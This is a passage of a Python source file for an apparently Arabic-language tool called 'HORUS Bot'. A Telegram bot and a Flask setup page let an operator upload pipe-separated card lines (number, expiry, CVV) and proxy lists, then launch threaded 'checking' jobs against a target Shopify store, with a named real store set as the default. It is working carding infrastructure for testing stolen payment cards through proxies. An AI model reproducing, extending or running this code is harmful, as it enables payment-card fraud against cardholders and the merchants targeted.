                fname = fobj.get("file_name","").lower()
                if "prox" in fname or all("@" in l for l in lines[:5]):
                    append_all = read_lines(PROXIES_FILE) + lines
                    write_lines(PROXIES_FILE, append_all)
                    tg_send(token, chat, f"🌐 تم حفظ {len(lines)} بروكسي.", get_kb())
                else:
                    if JOB["running"]:
                        tg_send(token, chat, "⏳ فحص شغال حالياً، انتظر."); return
                    t = threading.Thread(target=run_job, args=(lines, read_lines(PROXIES_FILE),
                        cfg.get("target"), token, chat, None), daemon=True)
                    msg = tg_send(token, chat, f"🚀 بدء فحص {len(lines)} بطاقة...")
                    if msg.get("ok"):
                        # save message id for edits
                        JOB["msg_id"] = msg["result"]["message_id"]
                    t.start()
        except Exception as e:
            tg_send(token, chat, f"❌ فشل الملف: {e}")
        return

    # proxy input
    if text.startswith("http://") or text.startswith("socks5://") or ("@" in text and ":" in text):
        append_line(PROXIES_FILE, text)
        tg_send(token, chat, f"🌐 تم حفظ البروكسي.\n<code>{_html.escape(text)}</code>", get_kb()); return

    # target url
    if text.startswith("http"):
        cfg["target"] = text; save_cfg(cfg)
        tg_send(token, chat, f"⚙️ تم تبديل الهدف:\n<code>{_html.escape(text)}</code>", get_kb()); return

    # card input
    if "|" in text and len(text.split("|")) == 4:
        if JOB["running"]:
            tg_send(token, chat, "⏳ فحص شغال حالياً، انتظر."); return
        append_line(CARDS_FILE, text)
        proxies = read_lines(PROXIES_FILE)
        t = threading.Thread(target=run_job, args=([text], proxies, cfg.get("target"),
            token, chat, None), daemon=True)
        msg = tg_send(token, chat, "🔍 بدء الفحص...")
        if msg.get("ok"): JOB["msg_id"] = msg["result"]["message_id"]
        t.start(); return

    tg_send(token, chat, "❓ غير مفهوم. /menu للقائمة.", get_kb())

def bot_loop():
    cfg = load_cfg()
    tok = cfg.get("bot_token",""); cid = cfg.get("chat_id","")
    if not tok:
        print("⚠️  لا يوجد bot_token في config.json — افتح اللوحة أضفه.")
        return
    print(f"🤖 البوت يعمل... chat_id={cid}")
    me = tg(tok, "getMe")
    if me.get("ok"):
        print(f"✅ البوت: @{me['result']['username']}")
    # clear old webhook if any
    tg(tok, "deleteWebhook")
    offset = 0
    while not BOT_STOP.is_set():
        try:
            r = tg(tok, "getUpdates", timeout=30, offset=offset, allowed_updates=["message","callback_query"])
            for u in r.get("result", []):
                offset = u["update_id"] + 1
                try: handle_update(u, tok, cfg)
                except Exception as e: print(f"handle err: {e}")
        except Exception as e:
            print(f"bot loop err: {e}")
            time.sleep(3)

def start_bot():
    global BOT_THREAD
    if BOT_THREAD and BOT_THREAD.is_alive(): return
    BOT_THREAD = threading.Thread(target=bot_loop, daemon=True)
    BOT_THREAD.start()

# ─── Flask: local setup page ───
app = Flask(__name__)

HTML = """<!doctype html><html lang="ar" dir="rtl"><head><meta charset="utf-8">
<title>HORUS Bot Setup</title>
<style>
body{background:#0b0f14;color:#c9d1d9;font-family:system-ui,sans-serif;margin:0;padding:20px}
.card{background:#111820;border:1px solid #1f2937;border-radius:10px;padding:16px;max-width:700px;margin:0 auto 14px}
h1{color:#58a6ff;margin:0 0 14px}
label{display:block;margin:8px 0 4px;color:#8b949e;font-size:13px}
input{width:100%;background:#0d1117;border:1px solid #30363d;color:#c9d1d9;border-radius:6px;padding:9px;font-family:monospace;font-size:13px}
button{background:#238636;border:0;color:#fff;border-radius:6px;padding:10px 18px;cursor:pointer;font-weight:600;margin-top:10px}
.msg{margin-top:8px;color:#58a6ff}
small{color:#8b949e;font-size:12px}
</style></head><body>
<div class="card">
<h1>🛡️ HORUS Bot Setup</h1>
<label>Telegram Bot Token</label>
<input id="tok" placeholder="123456:ABC-DEF..." value="{{tok}}">
<label>Telegram Chat ID (ايديك أو المجموعة)</label>
<input id="cid" placeholder="123456789" value="{{cid}}">
<label>Target Shopify Store</label>
<input id="tgt" value="{{tgt}}">
<button onclick="save()">💾 حفظ + تشغيل البوت</button>
<button onclick="test()">📨 اختبار</button>
<div class="msg" id="msg"></div>
<hr style="border-color:#1f2937;margin:14px 0">
<small>بعد الحفظ، روح لتلجرام وابعت للبوت: <code>/menu</code> — ومن هناك تفحص بطاقات وبروكسيات.</small>
</div>
<script>
async function save(){const d=await fetch('/api/config',{method:'POST',headers:{'Content-Type':'application/json'},
body:JSON.stringify({bot_token:tok.value,chat_id:cid.value,target:tgt.value})});const j=await d.json();
msg.textContent=j.ok?'✅ تم الحفظ وتشغيل البوت. ارجع لتلجرام.':'❌ '+j.error}
async function test(){const d=await fetch('/api/test',{method:'POST',headers:{'Content-Type':'application/json'},
body:JSON.stringify({bot_token:tok.value,chat_id:cid.value})});const j=await d.json();
msg.textContent=j.ok?'✅ وصلت الرسالة.':'❌ '+(j.error||'failed')}
</script></body></html>"""

@app.route("/")
def index():
    c = load_cfg()
    return render_template_string(HTML, tok=c.get("bot_token",""), cid=c.get("chat_id",""), tgt=c.get("target","https://obliphica.com"))

@app.route("/api/config", methods=["POST"])
def api_cfg():
    d = request.get_json(force=True) or {}
    c = load_cfg()
    c.update({"bot_token":d.get("bot_token","").strip(),
              "chat_id":d.get("chat_id","").strip(),
              "target":d.get("target","").strip() or "https://obliphica.com"})
    save_cfg(c)
    start_bot()
    return jsonify({"ok":True})

@app.route("/api/test", methods=["POST"])
def api_test():
    d = request.get_json(force=True) or {}
    r = tg_send(d.get("bot_token",""), d.get("chat_id",""), "✅ اختبار من HORUS Bot")
    return jsonify({"ok": r.get("ok",False), "error": r.get("description","")})

if __name__ == "__main__":
    print("🛡️  لوحة الإعداد → http://0.0.0.0:8080")
    start_bot()
    app.run(host="0.0.0.0", port=8080, debug=False, threaded=True)
